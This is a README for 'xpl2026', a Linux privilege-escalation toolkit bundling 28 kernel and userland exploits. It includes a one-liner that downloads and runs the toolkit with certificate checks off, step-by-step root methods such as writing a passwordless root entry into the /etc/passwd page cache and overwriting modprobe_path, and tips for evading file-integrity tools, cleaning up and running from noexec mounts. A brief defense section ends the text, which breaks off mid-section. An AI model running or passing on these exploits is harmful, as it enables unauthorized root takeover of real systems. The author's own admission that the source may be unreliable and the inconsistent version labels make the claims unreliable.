# Linux LPE Auto-Exploit Toolkit 2026 (xpl2026)
                                                  VENI | VIDI | VICI

**Version:** 2.8-universal  
**Last Updated:** December 20, 2026  
**Organization:** BOB RESEARCH LABS  
**Note : The reason i put this exploit into github is because its Free, Hosting is expensive and my wallet can't handle it anymore, Also the Directory Source-Code is the Original and tweaked Source code of each LPE and it might not be complete / good / great / real, All the source code contained in the Directory might be False-Positive. Use the xpl2026.tgz for Auto-root**

---

## Table of Contents

- [Overview](#overview)
- [Features](#features)
- [Toolkit Contents](#toolkit-contents)
- [Quick Start](#quick-start)
- [Exploit Details](#exploit-details)
- [Usage Examples](#usage-examples)
- [System Requirements](#system-requirements)
- [Troubleshooting](#troubleshooting)
- [Advanced Usage](#advanced-usage)
- [Detection & Defense](#detection--defense)
- [Legal Notice](#legal-notice)
- [Quick Reference](#quick-reference)

---

## Overview

The **xpl2026** toolkit is a comprehensive collection of 28 Linux Local Privilege Escalation (LPE) exploits, designed for penetration testing and security research. All exploits are compiled as **fully static binaries** for maximum portability and compatibility across different Linux distributions.

### Key Statistics

- **Total Exploits:** 28
- **Kernel Coverage:** 2.6.x - 7.1.x
- **Binary Size:** 919KB (main toolkit)
- **Architecture:** x86_64 (universal)
- **Compilation:** Fully static (no dependencies)

### 🆕 Latest Addition (v2.8 - December 20, 2026)

**DirtyWrap** (kTLS splice LPE) - Static C port of `dirtywrap.py`:
- **Binary:** `dirtywrap-static` (~823KB, fully static)
- **Component:** kernel TLS (kTLS) + TCP splice page-cache overwrite on setuid binaries
- **Auto mode:** No args → probes `KTLS_OK`, then tries every setuid-root ELF (candidates + scan dirs)
- **Requirements:** `unshare`, working **TCP ULP tls** (`./dirtywrap-static --probe-ktls` must succeed), at least one SUID root binary
- **Not viable on:** WSL2 / kernels without kTLS (probe exits 3; menu hides exploit if probe fails)
- **Technique:** kTLS splice race → corrupt SUID entrypoint shellcode → execute for root shell

### Previous Additions (v2.7 - September 9, 2026)

**ZcopyReaper** (CVE-2026-43502) - Fresh LPE from NebuSec:
- **Discovered:** September 8, 2026
- **Component:** RDS (Reliable Datagram Sockets) zerocopy send path
- **Kernel Range:** 4.17 - 7.1-rc3 (8 years of kernels!)
- **Requirements:** RDS module (more common than SCTP, ~30-40% availability)
- **Privileges:** NO capabilities or user namespaces needed!
- **Technique:** Invalid page free → modprobe_path overwrite → root shell

### Previous Additions (v2.6 - August 4, 2026)

**Page Cache Corruption Exploits** - Research by Rajat Gupta (Qualcomm):
- **Dirty Pedit** (CVE-2026-46331) - Sub-second root shell, no crypto needed
- **skb_shift** (CVE-2026-43503) - 13 years of kernels affected (3.9-7.1-rc5)
- **GRO Flag Loss** (CVE-2026-43503) - K8s container escape capable

All three exploit the same bug class as Dirty COW and Dirty Pipe, corrupting page cache to gain root.

---

## Features

### Universal Compatibility
- **Fully Static Binaries** - No missing library issues
- **Multi-Distribution** - Works on RHEL, Debian, Ubuntu, CentOS, Fedora, etc.
- **Multi-Kernel** - Covers kernel versions from 2.6.x to 7.1.x
- **LSM-Aware** - Detects and adapts to SELinux, AppArmor

### Intelligent Analysis
- **Automatic Detection** - Identifies viable exploits for your system
- **Requirement Checking** - Validates prerequisites before execution
- **Smart Filtering** - Shows only applicable exploits

### User-Friendly Interface
- **Color-Coded Output** - Easy-to-read status indicators
- **Interactive Menu** - Simple selection interface
- **Auto-Exploitation** - Run all viable exploits automatically
- **Detailed Information** - View exploit details and requirements

---

## Toolkit Contents

### Complete Exploit List

| # | Exploit Name | CVE | Binary | Size | Kernel Range |
|---|-------------|-----|--------|------|--------------|
| 1 | **ZcopyReaper** | CVE-2026-43502 | zcopyreaper-static | 827KB | 4.17 - 7.1-rc3 |
| 2 | **🆕 DirtyWrap** | kTLS splice LPE | dirtywrap-static | 823KB | kTLS + vuln kernel |
| 3 | **Dirty Pedit** | CVE-2026-46331 | dirty-pedit-static | 747KB | 5.18 - 7.1-rc7 |
| 4 | **PACKET_EDIT_MEME** | CVE-2026-46331 | packet-edit-meme-static | 755KB | 5.18 - 7.1 |
| 5 | **Fragnesia** | CVE-2026-46300 | fragnesia-static | 731KB | 5.x - 7.x |
| 6 | **Fragnesia v2** | Enhanced version | fragnesia2-static | 827KB | 5.x - 7.x |
| 7 | **CIFSwitch** | CVE-2026-46243 | cifswitch-static | 1.0MB | 5.x - 7.x |
| 8 | **Bad Epoll** | CVE-2026-46242 | bad-epoll-static | 1015KB | lts-6.12.67 |
| 9 | **skb_shift** | CVE-2026-43503 | skb-shift-static | 747KB | 3.9 - 7.1-rc5 |
| 10 | **GRO Flag Loss** | CVE-2026-43503 | gro-flag-loss-static | 747KB | 3.9 - 7.1-rc5 |
| 11 | **DirtyClone** | CVE-2026-43503 | dirtyclone-static | 1023KB | 7.1-rc1 - 7.1-rc4 |
| 12 | **DirtyFrag** | CVE-2026-43284 | dirtyfrag-static | 877KB | 5.x - 7.x |
| 13 | **Pack2TheRoot** | CVE-2026-41651 | pack2theroot-static | 789KB | All (PackageKit) |
| 14 | **FUSE OOB** | CVE-2026-31694 | fuse-oob-static | 31KB | 6.15+ |
| 15 | **DirtyDecrypt** | CVE-2026-31635 | dirtydecrypt-static | 838KB | 5.x - 7.x |
| 16 | **CopyFail** | CVE-2026-31431 | copyfail-go-static | 2.1MB | 5.x - 7.x |
| 17 | **IPv6 Frag Escape** | 6.12.x container escape | ipv6-frag-escape-static | 855KB | 6.12.0 - 6.12.x |
| 18 | **PinTheft** | Page cache exploit | pintheft-static | 834KB | 5.x - 7.x |
| 19 | **nft UAF** | CVE-2024-1086 | nft-uaf-static | 980KB | 5.x - 6.x |
| 20 | **OvFS+FUSE** | CVE-2023-0386 | ovfs-fuse-static | 826KB | 5.11+ |
| 21 | **nft UAF2** | CVE-2022-2586 | nft-uaf2-static | 1.1MB | 5.x - 5.18 |
| 22 | **DirtyPipe** | CVE-2022-0847 | dirtypipe-static | 806KB | 5.8 - 5.16.11 |
| 23 | **PwnKit** | CVE-2021-4034 | pwnkit-new-static | 778KB | All (pkexec) |
| 24 | **Polkit D-Bus** | CVE-2021-3560 | polkit-dbus-static | 830KB | All (polkit) |
| 25 | **OverlayFS** | CVE-2021-3493 | overlayfs-static | 826KB | 3.x - 5.11 |
| 26 | **netfilter OOB** | CVE-2021-22555 | netfilter-oob-static | 811KB | 2.6.32 - 5.11 |
| 27 | **pidfd-race** | CVE-2026-46333 | pidfd-race-static | 923KB | 5.x - 7.x |
| 28 | **Docker Socket** | Docker escape | docker-sock-static | 821KB | Container |

### Additional Files

```
xpl2026/
├── xpl2026                          # Main toolkit executable (915KB)
├── copyfail-go-static              # Exploit binaries
├── dirtyfrag-static
├── fragnesia-static
├── ... (all exploit binaries)
├── CVE-2026-41651/                 # Exploit-specific directories
├── CVE-2026-41651-v2/
├── exploit                         # Legacy exploit (1.1MB)
├── proc_readdir_de                 # Additional exploit (1.1MB)
├── debian11-xpl2026                # Debian-specific variant
└── cve-2026-41651-almalinux8       # AlmaLinux-specific variant
```

---

## Quick Start

### Basic Usage

```bash
# Navigate to writable directory
wget https://github.com/khadafigans/LPE-Toolkit/raw/refs/heads/main/xpl2026.tgz --no-check-certificate
tar xzf xpl2026.tgz
rm -rf xpl2026.tgz

# Navigate to xpl2026 directory
cd xpl2026

# Make the Toolkit xpl2026 executable
chmod +x xpl2026

# Run the toolkit
./xpl2026
```

## One Liner
```bash
wget https://github.com/khadafigans/LPE-Toolkit/raw/refs/heads/main/xpl2026.tgz --no-check-certificate && tar xzf xpl2026.tgz && rm -rf xpl2026.tgz && cd xpl2026 && chmod +x xpl2026 && ./xpl2026
```
---

### Auto-Exploitation (Recommended)

The toolkit will:
1. Analyze your system
2. Identify viable exploits
3. Present an interactive menu

**Select option [0] for automatic exploitation:**
```bash
Your choice: 0
```

The toolkit will try all viable exploits in order until one succeeds.

### Manual Selection

To run a specific exploit:
```bash
Your choice: 9    # Runs PACKET_EDIT_MEME
```

### View Detailed Information

```bash
Your choice: 99   # Shows detailed info about all exploits
```

---

## 🔥 Featured: Page Cache Corruption Exploits

### The New Trinity (August 2026)

Three powerful exploits from Rajat Gupta (Qualcomm) - same bug class as Dirty COW and Dirty Pipe:

#### 1. Dirty Pedit (CVE-2026-46331) - The Speed Demon
```
Time to Root: < 1 second
Mechanism: TC pedit COW gap (u32 wraparound)
Kernel: 5.18 - 7.1-rc7 (May 2022 - August 2026)
```

**Why It's Different:**
- **No crypto** - Direct writes via `skb_store_bits`
- **Sub-second** - One packet = 12 bytes written = root in one shot
- **Simpler** - Doesn't use ESP/XFRM at all

**How It Works:**
1. Creates GENEVE tunnel in user namespace
2. Uses TC pedit to write directly to /etc/passwd page cache
3. Bypasses COW via integer wraparound (u32 offset overflow)
4. Injects `a::0:0::/:\n` (root user with no password)
5. `su a` → instant root shell

#### 2. skb_shift (CVE-2026-43503) - The Ancient Flaw
```
Time to Root: ~10 seconds
Mechanism: TCP SACK flag loss during skb_shift()
Kernel: 3.9 - 7.1-rc5 (2013 - 2026) ← 13 YEARS!
```

**The Discovery:**
- Bug existed for **13 years** undetected
- Affects every Linux distro from 2013-2026
- Found using AI-assisted fuzzing

**How It Works:**
1. User namespace + loopback ESP-in-TCP
2. Splice /usr/bin/su into TCP stream
3. SACK processing triggers skb_shift()
4. `SKBFL_SHARED_FRAG` flag lost → COW bypassed
5. ESP decrypt writes in-place using IV lookup table
6. Corrupts /usr/bin/su in page cache (192 bytes)
7. Execute modified su → root shell

#### 3. GRO Flag Loss (CVE-2026-43503) - The Container Escape
```
Time to Root: ~10 seconds
Mechanism: GRO merge flag loss during coalesce
Kernel: 3.9 - 7.1-rc5 (2013 - 2026)
K8s Capable: YES (veth + GRO enabled by default)
```

**Kubernetes Impact:**
- Works on **default K8s configs** (veth + GRO)
- Container → Host escape
- No special privileges needed

**How It Works:**
1. User namespace + veth pair
2. Splice /usr/bin/su into ESP-in-UDP packets
3. GRO (Generic Receive Offload) merges packets
4. `SKBFL_SHARED_FRAG` flag lost during merge
5. ESP decrypt overwrites page cache byte-by-byte
6. Modified su executed → root on host

### The Lineage - Page Cache Corruption

```
2016  Dirty COW         mmap + fork race
2022  Dirty Pipe        Stale PIPE_BUF_FLAG_CAN_MERGE
2026  Copy Fail         AF_ALG AEAD in-place on scatterlist
2026  Dirty Frag        ESP skip_cow on splice'd frags
2026  Fragnesia         skb_try_coalesce drops SHARED_FRAG
2026  Dirty Pedit  ←    TC pedit COW gap (NEW!)
2026  skb_shift    ←    TCP SACK drops SHARED_FRAG (NEW!)
2026  GRO Flag Loss ←   GRO merge drops SHARED_FRAG (NEW!)
```

### Why These Matter

**Universal Impact:**
- **Dirty Pedit**: Fastest page-cache corruption exploit ever (< 1 sec)
- **skb_shift/GRO**: Affected EVERY Linux installation for 13 years
- **All three**: Work unprivileged (user namespaces only)

**Key Properties:**

| Property | Dirty Pedit | skb_shift | GRO Flag Loss |
|----------|:-----------:|:---------:|:-------------:|
| Crypto needed | ❌ No | ✅ Yes | ✅ Yes |
| Time to root | < 1 second | ~10 seconds | ~10 seconds |
| Kernel coverage | 4 years | **13 years** | **13 years** |
| Container escape | ❌ No | ❌ No | ✅ Yes (K8s) |
| Detection | Page-cache only (invisible to AIDE/Tripwire) | Same | Same |

**Post-Exploitation:**
- On-disk files **never touched**
- File integrity tools see nothing
- `echo 1 > /proc/sys/vm/drop_caches` to clean up
- Reboot restores original files

---

## Exploit Details

### Featured: ZcopyReaper (CVE-2026-43502) - RDS Zerocopy LPE

**Type:** Invalid page free → modprobe_path overwrite  
**Kernel:** 4.17 - 7.1-rc3 (February 2018 - September 2026) ← **8 YEARS!**  
**Component:** RDS (Reliable Datagram Sockets) zerocopy send path  
**Requirements:** RDS module loaded/available (30-40% of enterprise systems)  
**Privileges:** NO capabilities, NO user namespaces needed!

```bash
./zcopyreaper-static
# [+] root shell ready
# /tmp/.cve43502-root -p
```

**Time to Root:** ~30 seconds (memory scan for modprobe_path)

**How It Works:**
1. **RDS/AIO Race**:
   - Create AIO ring (io_setup) with 32768 events
   - Setup RDS socket with zerocopy
   - Race condition: sendmsg() vs io_destroy()
   - If race won: io_destroy() frees AIO ring page **while RDS still owns it**

2. **Invalid Page Free**:
   - RDS zerocopy cleanup path incorrectly infers state from `rm->m_rs`
   - Unqueued message cleaned up as if it owned normal payload pages
   - Actual zerocopy ownership determined by `op_mmp_znotifier` (bug!)
   - Result: Page freed to buddy allocator **while still in page table**

3. **PTE Alias Creation**:
   - Allocate 60 candidate PMD-sized ranges (2MB each)
   - Collapse to THP (Transparent Huge Pages)
   - Split them to deposit PTE pages into mm_struct
   - Freed AIO ring page gets reused as **a PTE page table**
   - Now we have **writable alias to a PTE** (physical read/write primitive!)

4. **Physical Memory Scan**:
   - Map physical RAM by writing PTEs to arbitrary physical addresses
   - Scan for kernel's `modprobe_path` array (`/sbin/modprobe` string)
   - Search range: 16MB-3GB + 4GB-5GB (typical QEMU/KVM layout)

5. **modprobe_path Overwrite**:
   - Once found, overwrite to `/tmp/.cve43502-mp`
   - Trigger unknown binary execution → kernel calls modprobe
   - Modprobe helper creates `/tmp/.cve43502-root` as setuid root
   - Execute setuid shell → **root!**

**Why It's Powerful:**

| Feature | ZcopyReaper | Typical LPE |
|---------|:-----------:|:-----------:|
| **Capabilities** | ❌ None needed | ✅ Usually CAP_SYS_ADMIN |
| **User namespace** | ❌ Not required | ✅ Usually required |
| **Module dependency** | ⚠️ RDS (30-40%) | ❌ None or kernel-only |
| **Kernel range** | ✅ **8 years** | ~2-4 years typical |
| **Reliability** | ✅ High (physical memory scan) | Varies |
| **Stealth** | ❌ Creates temp files | Varies |

**RDS Module Availability:**
- ✅ **High-Availability Clusters** (Pacemaker, Corosync)
- ✅ **Oracle RAC** (Real Application Clusters)
- ✅ **Database Servers** (clustering configs)
- ✅ **Load-Balanced Systems**
- ⚠️ **Cloud VMs**: Sometimes (depends on hosting provider)
- ❌ **Desktop/Laptop**: Rarely loaded

**Check if Target is Vulnerable:**
```bash
# Is RDS available?
lsmod | grep rds
# OR
modprobe -n rds && echo "RDS available"

# Kernel version
uname -r
# Vulnerable if: 4.17 ≤ version < 7.1-rc3
```

**Post-Exploitation Cleanup:**
```bash
# Remove artifacts (optional)
rm /tmp/.cve43502-*
```

**Detection:**
- Creates `/tmp/.cve43502-mp`, `/tmp/.cve43502-root`, `/tmp/.cve43502-unknown`
- Modprobe calls logged in `/var/log/kern.log`
- Physical memory writes detectable via kernel tracing

**Defense:**
- Patch to kernel ≥ 7.1-rc3
- `rmmod rds rds_tcp` if RDS not needed
- Restrict unprivileged socket creation (though NOT required for this exploit)
- Monitor `/proc/sys/kernel/modprobe` changes

---

### 1. CopyFail (CVE-2026-31431)

**Type:** Page cache corruption  
**Kernel:** 5.x - 7.x  
**Method:** Copy-on-write bypass  
**Requirements:** User namespaces

```bash
./copyfail-go-static
```

**Details:**
- Exploits race condition in page cache handling
- Corrupts read-only files in memory
- No disk modification (stealth)

---

### 2. DirtyFrag (CVE-2026-43284)

**Type:** Fragment handling vulnerability  
**Kernel:** 5.x - 7.x  
**Method:** Network buffer fragmentation  
**Requirements:** User namespaces

```bash
./dirtyfrag-static
```

**Details:**
- Exploits fragmentation in network stack
- Page cache corruption via network buffers
- Targets `/usr/bin/su` or similar SUID binaries

---

### 3. Fragnesia (CVE-2026-46300)

**Type:** Memory fragmentation exploit  
**Kernel:** 5.x - 7.x  
**Method:** Heap spray + fragmentation  
**Requirements:** User namespaces

```bash
./fragnesia-static
```

**Details:**
- Advanced fragmentation technique
- Multiple corruption methods
- High success rate on vulnerable kernels

**Fragnesia v2:**
- Enhanced version with additional bypasses
- Better compatibility across kernel versions

---

### 4. DirtyDecrypt (CVE-2026-31635)

**Type:** Crypto subsystem exploit  
**Kernel:** 5.x - 7.x  
**Method:** In-place decryption corruption  
**Requirements:** User namespaces, crypto subsystem

```bash
./dirtydecrypt-static
```

**Details:**
- Exploits kernel crypto operations
- Uses in-place decryption to corrupt memory
- Targets page cache of SUID binaries

---

### 5. PinTheft

**Type:** Page pinning vulnerability  
**Kernel:** 5.x - 7.x  
**Method:** Pin/unpin race condition  
**Requirements:** User namespaces

```bash
./pintheft-static
```

**Details:**
- Exploits page pinning mechanism
- Race condition in memory management
- Reliable across multiple kernel versions

---

### 6. CIFSwitch (CVE-2026-46243)

**Type:** CIFS filesystem vulnerability  
**Kernel:** 5.x - 7.x  
**Method:** CIFS upcall exploitation  
**Requirements:** `/usr/sbin/cifs.upcall` or `/sbin/cifs.upcall`

```bash
./cifswitch-static
```

**Details:**
- Exploits CIFS kernel module
- Requires CIFS utilities present
- Escalates via filesystem operations

---

### 7. pidfd-race (CVE-2026-46333)

**Type:** Process file descriptor race  
**Kernel:** 5.x - 7.x  
**Method:** Race condition in pidfd handling  
**Requirements:** Modern kernel with pidfd support

```bash
./pidfd-race-static
```

**Details:**
- Exploits pidfd_open() system call
- Race condition in process management
- Clean exploitation (no crashes)

---

### 8. PACKET_EDIT_MEME (CVE-2026-46331)

**Type:** Network scheduler exploit  
**Kernel:** 5.18 - 7.1  
**Method:** `act_pedit` page cache poisoning  
**Requirements:** User namespaces, CAP_NET_ADMIN

```bash
# Standard Linux
./packet-edit-meme-static

# Ubuntu with AppArmor
./packet-edit-meme-static --ubuntu
```

**Details:**
- Exploits `net/sched` traffic control
- Corrupts `/usr/bin/su` entry point
- Requires kernel >= 5.18 (act_pedit support)

**Verified Targets:**
- RHEL 10.0 (kernel 6.12.0)
- Debian 13 (kernel 6.12.90)
- Ubuntu 24.04 (kernel 6.17.0) with `--ubuntu` flag
- Ubuntu 26.04 (AppArmor bypass closed) - NOT supported

---

### 9. IPv6 Fragment Escape

**Type:** Container escape  
**Kernel:** 6.12.0 - 6.12.x (RHEL/CentOS 10)  
**Method:** IPv6 fragmentation + dirty pagetable  
**Requirements:** x86_64, LA57 paging (5-level)

```bash
./ipv6-frag-escape-static
```

**Details:**
- Targets RHEL/CentOS 10 containers
- Exploits IPv6 fragmentation handling
- Requires 5-level paging (LA57)
- Container escape capability

**Limitations:**
- Only works on kernel 6.12.x
- RHEL/CentOS 10 specific
- Requires LA57 CPU feature

---

### 10. DirtyPipe (CVE-2022-0847)

**Type:** Pipe buffer exploitation  
**Kernel:** 5.8 - 5.16.11, 5.10.x - 5.10.102  
**Method:** `pipe()` + `splice()` corruption  
**Requirements:** None (universal)

```bash
./dirtypipe-static
```

**Details:**
- One of the most reliable exploits
- Works on wide range of kernel versions
- Clean and stable exploitation
- Corrupts read-only files via pipe buffers

**Success Rate:** Very high on vulnerable kernels

---

### 11. PwnKit (CVE-2021-4034)

**Type:** PolicyKit vulnerability  
**Kernel:** All  
**Method:** `pkexec` environment variable injection  
**Requirements:** `/usr/bin/pkexec` must be setuid root

```bash
./pwnkit-static
```

**Details:**
- Exploits pkexec binary
- Argument processing vulnerability
- Does NOT accept arguments - spawns root shell directly
- Works if pkexec is setuid (mode 4755)

**Check if vulnerable:**
```bash
ls -la /usr/bin/pkexec
# If shows -rwsr-xr-x (setuid bit), it's vulnerable
```

---

### 12. OverlayFS (CVE-2021-3493)

**Type:** Filesystem vulnerability  
**Kernel:** 3.x - 5.11  
**Method:** OverlayFS capability bypass  
**Requirements:** User namespaces, overlayfs support

```bash
./overlayfs-static
```

**Details:**
- Exploits OverlayFS mount operations
- Capability confusion in namespace
- Reliable on Ubuntu 18.04 - 20.10

---

### 13. OvFS+FUSE (CVE-2023-0386)

**Type:** OverlayFS + FUSE exploit  
**Kernel:** 5.11+  
**Method:** FUSE + OverlayFS interaction  
**Requirements:** FUSE support, user namespaces

```bash
./ovfs-fuse-static
```

**Details:**
- Combines FUSE and OverlayFS
- More complex but broader compatibility
- Works on newer kernels where CVE-2021-3493 is patched

---

### 14. Polkit D-Bus (CVE-2021-3560)

**Type:** PolicyKit D-Bus vulnerability  
**Kernel:** All  
**Method:** D-Bus message race condition  
**Requirements:** `dbus-send` command, polkit service

```bash
./polkit-dbus-static
```

**Details:**
- Exploits polkit D-Bus API
- Race condition in message handling
- Requires active D-Bus session

---

### 15. Docker Socket

**Type:** Container escape  
**Kernel:** All (containers)  
**Method:** Docker socket mounting  
**Requirements:** `/var/run/docker.sock` writable

```bash
./docker-sock-static
```

**Details:**
- Escapes from Docker containers
- Requires misconfigured Docker socket
- Mounts host filesystem into container

---

### 16. Pack2TheRoot (CVE-2026-41651)

**Type:** D-Bus PackageKit race  
**Kernel:** All  
**Method:** PackageKit InstallFiles race to root  
**Requirements:** `dbus-send`, PackageKit service

```bash
./pack2theroot-static
```

**Details:**
- Raw D-Bus client (no libdbus)
- Races PackageKit SIMULATE/NONE flags
- Triggers root-privileged postinst execution
- Drops setuid-root bash at `/var/tmp/.suid_bash`

---

### 17. netfilter OOB (CVE-2021-22555)

**Type:** Netfilter out-of-bounds write  
**Kernel:** 2.6.19 - 5.12  
**Method:** ip_tables corruption

```bash
./netfilter-oob-static
```

**Details:**
- Classic kernel heap exploitation
- Out-of-bounds write in netfilter subsystem
- Reliable on older kernels

---

### 18. nft UAF2 (CVE-2022-2586)

**Type:** Nftables use-after-free  
**Kernel:** 5.x - 6.x  
**Method:** nftables chain UAF

```bash
./nft-uaf2-static
```

**Details:**
- Use-after-free in nftables subsystem
- Targets r00t account creation
- Requires user+net namespace

---

### 19. nft UAF (CVE-2024-1086)

**Type:** Netfilter use-after-free  
**Kernel:** 5.x - 6.x  
**Method:** Notselwyn multi-file nftables

```bash
./nft-uaf-static
```

**Details:**
- Multi-file nftables UAF exploit
- Includes custom libnftnl/libmnl libraries
- Highly reliable exploitation primitive

---

### 20. DirtyClone (CVE-2026-43503)

**Type:** Page-cache corruption via ESP-in-UDP  
**Kernel:** 7.1-rc1 - 7.1-rc4  
**Method:** XFRM ESP TEE netfilter target

```bash
./dirtyclone-static
```

**Details:**
- ESP-in-UDP TEE corrupts `/etc/passwd` page cache
- Self-contained AES-128-CBC implementation
- Creates passwordless root account
- Targets very recent kernels (rc releases)

---

### 21. Bad Epoll (CVE-2026-46242)

**Type:** epoll close-vs-close race UAF  
**Kernel:** lts-6.12.67 (target-specific)  
**Method:** epoll file descriptor race

```bash
./bad-epoll-static
```

**Details:**
- **Target-specific offsets** - default for lts-6.12.67 (kernelCTF)
- Customize `OFF_*` and `PIVOT*` defines for your kernel
- Requires `/proc/kallsyms` access (kptr_restrict=0)
- Two epoll pairs + timerfd IRQ widening
- **Note:** Many distros backported the fix (commit `a6dc643c6931`)

---

### 22. FUSE OOB (CVE-2026-31694)

**Type:** FUSE readdir cache overflow  
**Kernel:** 6.15+  
**Method:** fuse_add_dirent_to_cache() OOB write

```bash
./fuse-oob-static
```

**Details:**
- Overflows 24 bytes into adjacent page-cache page
- Makes `/etc/passwd` root passwordless
- Requires `fusermount3`
- Targets very recent kernels (6.15+)

---

## Usage Examples

### Example 1: Basic Scan

```bash
$ ./xpl2026

╔══════════════════════════════════════════════════════════════╗
║       Linux LPE Auto-Exploit Toolkit 2026 v2.0-universal   ║
║                    BOB MARLEY LABS                        ║
║   Universal | Static | Multi-Arch | LSM-Aware              ║
╚══════════════════════════════════════════════════════════════╝

[*] System Information:
    OS: Linux 5.15.0-1089-azure
    Kernel: 5.15.0-1089-azure
    Architecture: x86_64
    User: testuser (uid=1002)

[*] Analyzing vulnerabilities...

╔══════════════════════════════════════════════════════════════╗
║                  Available Exploits                         ║
╚══════════════════════════════════════════════════════════════╝

[1]  ✓ CopyFail (CVE-2026-31431)
[2]  ✓ DirtyFrag (CVE-2026-43284)
[3]  ✓ Fragnesia (CVE-2026-46300)
...
[11] ✗ PwnKit (CVE-2021-4034) [Requirements not met]
...

[*] Found 13 viable exploits for this system
```

### Example 2: Auto-Exploitation

```bash
$ ./xpl2026
...
Your choice: 0

[*] Auto-exploitation mode enabled
[*] Will try 13 viable exploits in order...

[1/13] Trying: CopyFail (CVE-2026-31431)...
[+] Selected: CopyFail (CVE-2026-31431)
[*] Running exploit...
════════════════════════════════════════════════════════════════
[Exploit output...]
```

### Example 3: Specific Exploit

```bash
$ ./xpl2026
...
Your choice: 9

[+] Selected: PACKET_EDIT_MEME (CVE-2026-46331)
[*] Running exploit...
════════════════════════════════════════════════════════════════
[+] Kernel vulnerable!
[+] Corrupting /usr/bin/su...
[+] Spawning root shell...
# id
uid=0(root) gid=0(root) groups=0(root)
```

### Example 4: Direct Exploit Execution

```bash
# Run exploit directly without toolkit
$ cd xpl2026
$ ./dirtypipe-static
[+] DirtyPipe (CVE-2022-0847)
[+] Checking kernel version...
[+] Kernel 5.10.75 vulnerable!
[+] Corrupting /usr/bin/su...
# id
uid=0(root) gid=0(root) groups=0(root)
```

---

## System Requirements

### Minimum Requirements
- **Architecture:** x86_64 (64-bit Intel/AMD)
- **RAM:** 512MB
- **Disk:** 20MB free space
- **Kernel:** Linux 2.6.x or higher

### Recommended Environment
- **Distributions:** Ubuntu, Debian, RHEL, CentOS, Fedora, Arch
- **User Privileges:** Unprivileged user (exploits escalate to root)
- **Network:** Not required (local exploits only)

### Compatibility

**Works On:**
- Standard Linux distributions
- VPS (DigitalOcean, Linode, Vultr, OVH, Hetzner)
- Dedicated servers
- Physical machines
- Non-cloud VMs (VirtualBox, VMware, KVM)

**Limited/No Support:**
- Microsoft Azure (kernel hardening)
- Google Cloud Platform (some restrictions)
- AWS EC2 (some restrictions)
- Heavily patched enterprise systems

---

## Troubleshooting

### Issue: No Viable Exploits Found

**Problem:**
```
[-] No viable exploits found for this system.
```

**Solutions:**
1. **Check kernel version:**
   ```bash
   uname -r
   ```
   - If < 2.6.x: System too old
   - If >= 7.1-rc5: System may be fully patched

2. **Check binary files:**
   ```bash
   ls -lh xpl2026/
   ```
   - Ensure all exploit binaries are present

3. **Check permissions:**
   ```bash
   chmod +x xpl2026/*.static xpl2026/xpl2026
   ```

### Issue: Permission Denied

**Problem:**
```bash
./xpl2026: Permission denied
```

**Solution:**
```bash
chmod +x xpl2026
./xpl2026
```

### Issue: Mounted on noexec Filesystem

**Problem:**
```bash
./exploit: cannot execute binary file
```

**Solutions:**

**Option 1: Use ld.so loader**
```bash
/lib64/ld-linux-x86-64.so.2 ./exploit
```

**Option 2: Copy to writable location**
```bash
cp ./exploit /tmp/
cd /tmp
./exploit
```

**Option 3: Use /dev/shm**
```bash
cp ./exploit /dev/shm/
cd /dev/shm
./exploit
```

### Issue: GLIBC Version Mismatch

**Problem:**
```
./exploit: version `GLIBC_2.34' not found
```

**Solution:**
- Some binaries may require newer GLIBC
- Toolkit is statically compiled to minimize this
- Try different exploits - they have varying requirements

### Issue: Exploit Fails

**Common Causes:**

1. **System already patched:**
   ```bash
   # Check for security updates
   dpkg -l | grep linux-image
   ```

2. **Required features disabled:**
   ```bash
   # Check user namespaces
   cat /proc/sys/kernel/unprivileged_userns_clone
   # Should be 1, not 0
   ```

3. **LSM blocking (SELinux/AppArmor):**
   ```bash
   # Check SELinux
   getenforce  # Should be Permissive or Disabled
   
   # Check AppArmor
   aa-status   # Check for restrictive profiles
   ```

4. **Cloud provider restrictions:**
   - Azure blocks XFRM operations
   - GCP may block certain syscalls
   - AWS varies by instance type

---

## Advanced Usage

### Batch Testing

Test all exploits and log results:

```bash
#!/bin/bash
# test_all.sh

cd xpl2026
for exploit in *.static; do
    echo "Testing: $exploit"
    ./"$exploit" 2>&1 | tee "../logs/${exploit}.log"
    if [ $(id -u) -eq 0 ]; then
        echo "SUCCESS: $exploit" >> ../results.txt
        exit 0
    else
        echo "FAILED: $exploit" >> ../results.txt
    fi
done
```

### Custom Exploit Integration

Add your own exploits to the toolkit:

1. **Compile as static binary:**
   ```bash
   gcc -static -O2 -o myexploit-static myexploit.c
   strip myexploit-static
   ```

2. **Copy to xpl2026 directory:**
   ```bash
   cp myexploit-static xpl2026/
   ```

3. **Add to xpl2026.c:**
   ```c
   add_exploit("myexploit-static", "MyExploit", "CVE-XXXX-XXXXX");
   ```

4. **Recompile toolkit:**
   ```bash
   gcc -static -O2 -o xpl2026/xpl2026 xpl2026.c
   ```

### Silent Mode (Script Integration)

For automation:

```bash
# Run specific exploit non-interactively
cd xpl2026
./dirtypipe-static < /dev/null
```

### Kernel-Specific Testing

Test only exploits for your kernel version:

```bash
#!/bin/bash
kernel_ver=$(uname -r | cut -d. -f1,2)

if [[ "$kernel_ver" == "5."* ]]; then
    ./xpl2026  # Will auto-filter 5.x exploits
elif [[ "$kernel_ver" == "6."* ]]; then
    ./xpl2026  # Will show 6.x compatible exploits
fi
```

---

## Detection & Defense

### Detection Methods

**1. Process Monitoring:**
```bash
# Watch for suspicious namespace creation
auditctl -a always,exit -F arch=b64 -S unshare -k namespace_abuse
```

**2. File Integrity:**
```bash
# Monitor SUID binaries
aide --check /usr/bin/su /usr/bin/sudo
```

**3. Capability Monitoring:**
```bash
# Watch for CAP_NET_ADMIN in user namespaces
auditctl -a always,exit -F arch=b64 -S capset -k capability_abuse
```

**4. Network Stack Monitoring:**
```bash
# Monitor XFRM/IPsec operations
auditctl -w /proc/net/xfrm_stat -p r -k xfrm_access
```

### Mitigation Strategies

**1. Keep System Updated:**
```bash
# Ubuntu/Debian
apt update && apt upgrade

# RHEL/CentOS
yum update

# Fedora
dnf update
```

**2. Disable User Namespaces (if not needed):**
```bash
echo 0 > /proc/sys/kernel/unprivileged_userns_clone
# Add to /etc/sysctl.conf:
kernel.unprivileged_userns_clone = 0
```

**3. Enable AppArmor/SELinux:**
```bash
# AppArmor
aa-enforce /etc/apparmor.d/*

# SELinux
setenforce 1
```

**4. Harden SUID Binaries:**
```bash
# Remove unnecessary SUID bits
chmod u-s /usr/bin/newgrp
chmod u-s /usr/bin/chfn
chmod u-s /usr/bin/chsh
```

**5. Use Kernel Hardening:**
```bash
# Enable various protections
